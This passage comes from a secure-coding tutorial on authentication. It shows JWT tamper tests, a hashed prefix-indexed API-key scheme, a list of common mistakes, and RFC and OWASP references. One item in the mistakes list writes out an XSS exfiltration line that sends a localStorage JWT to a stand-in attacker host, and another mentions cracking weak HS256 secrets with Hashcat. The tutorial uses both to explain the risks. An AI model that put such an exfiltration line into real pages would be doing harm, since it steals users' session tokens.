const tamperedPay = b64urlEncode(JSON.stringify({ ...decodedWithoutKey, role: 'admin' }));
const tamperedJwt = `${validJwt.split('.')[0]}.${tamperedPay}.${validJwt.split('.')[2]}`;
assert.throws(() => verifyEdDsaJwt(tamperedJwt, verifyOpts), /Invalid JWT signature/);
console.log('Attack 2 (payload tampering) blocked cleanly.');

// --- Part 2: Prefix-Indexed Machine-to-Machine API Keys ---
const apiKeyDb = new Map();

function createApiKey(workspaceId, scopes) {
  const prefix = randomBytes(4).toString('hex');
  const secretPart = randomBytes(32).toString('hex');
  const fullKey = `df_live_${prefix}_${secretPart}`;
  const keyDigest = createHash('sha256').update(fullKey, 'utf8').digest();

  apiKeyDb.set(prefix, { prefix, keyDigest, workspaceId, scopes, revoked: false });
  return { fullKey, displayPrefix: `df_live_${prefix}` };
}

function authenticateApiKey(rawKey) {
  const match = /^df_live_([a-f0-9]{8})_[a-f0-9]{64}$/.exec(rawKey ?? '');
  if (!match) return null;
  const record = apiKeyDb.get(match[1]);
  if (!record || record.revoked) return null;

  const candidateDigest = createHash('sha256').update(rawKey, 'utf8').digest();
  if (!timingSafeEqual(candidateDigest, record.keyDigest)) return null;
  return { workspaceId: record.workspaceId, scopes: record.scopes };
}

const issued = createApiKey('ws_acme', ['documents:read', 'documents:write']);
console.log('Created API key display prefix:', issued.displayPrefix);
const authResult = authenticateApiKey(issued.fullKey);
assert.equal(authResult?.workspaceId, 'ws_acme');
console.log('Authenticated API key workspace:', authResult.workspaceId, 'scopes:', authResult.scopes);

const badKey = issued.fullKey.slice(0, -1) + (issued.fullKey.endsWith('0') ? '1' : '0');
assert.equal(authenticateApiKey(badKey), null);
console.log('Tampered API key rejected cleanly.');
```
::::

---

## Common Mistakes and Production Failure Scenarios

1. **Storing long-lived JWTs in `localStorage` and calling it "secure".** Any XSS vulnerability on the page executes `fetch('https://evil.test?t=' + localStorage.getItem('jwt'))` and steals full account access. If a browser app uses access JWTs, keep the access token in JavaScript closure memory (lost on refresh) and store the rotating refresh token in an `HttpOnly`, `Secure`, `SameSite=Lax` cookie scoped to `/auth/refresh`.
2. **Using a weak HMAC secret (`JWT_SECRET="secret123"`).** Unlike server-side sessions, an attacker who captures *one* `HS256` JWT can run an **offline GPU brute-force attack** against `JWT_SECRET` using Hashcat—and once they crack the secret, they can forge admin tokens for every user in your system! Always generate at least 256 bits (`randomBytes(32)`) for HMAC keys or use asymmetric `EdDSA`/`RS256`.
3. **Treating JWTs as encrypted storage.** Teams routinely dump tenant secrets, internal database IDs, or email lists into JWT payloads only to discover third-party analytics tools or proxy logs captured the token and decoded every field.
4. **Shipping API keys without expiration or scope limits.** A single "god-mode" API key created in 2024 and pasted into a developer's CI pipeline becomes a permanent full-account backdoor. Always scope API keys to specific workspaces and capabilities (`documents:read` vs `documents:write`), record `last_used_at`, and support zero-downtime key rotation by allowing multiple active keys per workspace.
5. **Ignoring clock skew on `exp` and `nbf`.** In distributed systems, server clocks drift by seconds. Allow a small, bounded clock tolerance (e.g., 30 seconds) when verifying `nbf` (Not Before) and `exp`, and keep NTP synchronized across hosts.

---

## References and Further Reading

- [RFC 7519: JSON Web Token (JWT)](https://datatracker.ietf.org/doc/html/rfc7519)
- [RFC 8725: JSON Web Token Best Current Practices](https://datatracker.ietf.org/doc/html/rfc8725)
- [OWASP JSON Web Token Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/JSON_Web_Token_for_Java_Cheat_Sheet.html)
- [The Copenhagen Book](https://thecopenhagenbook.com/)
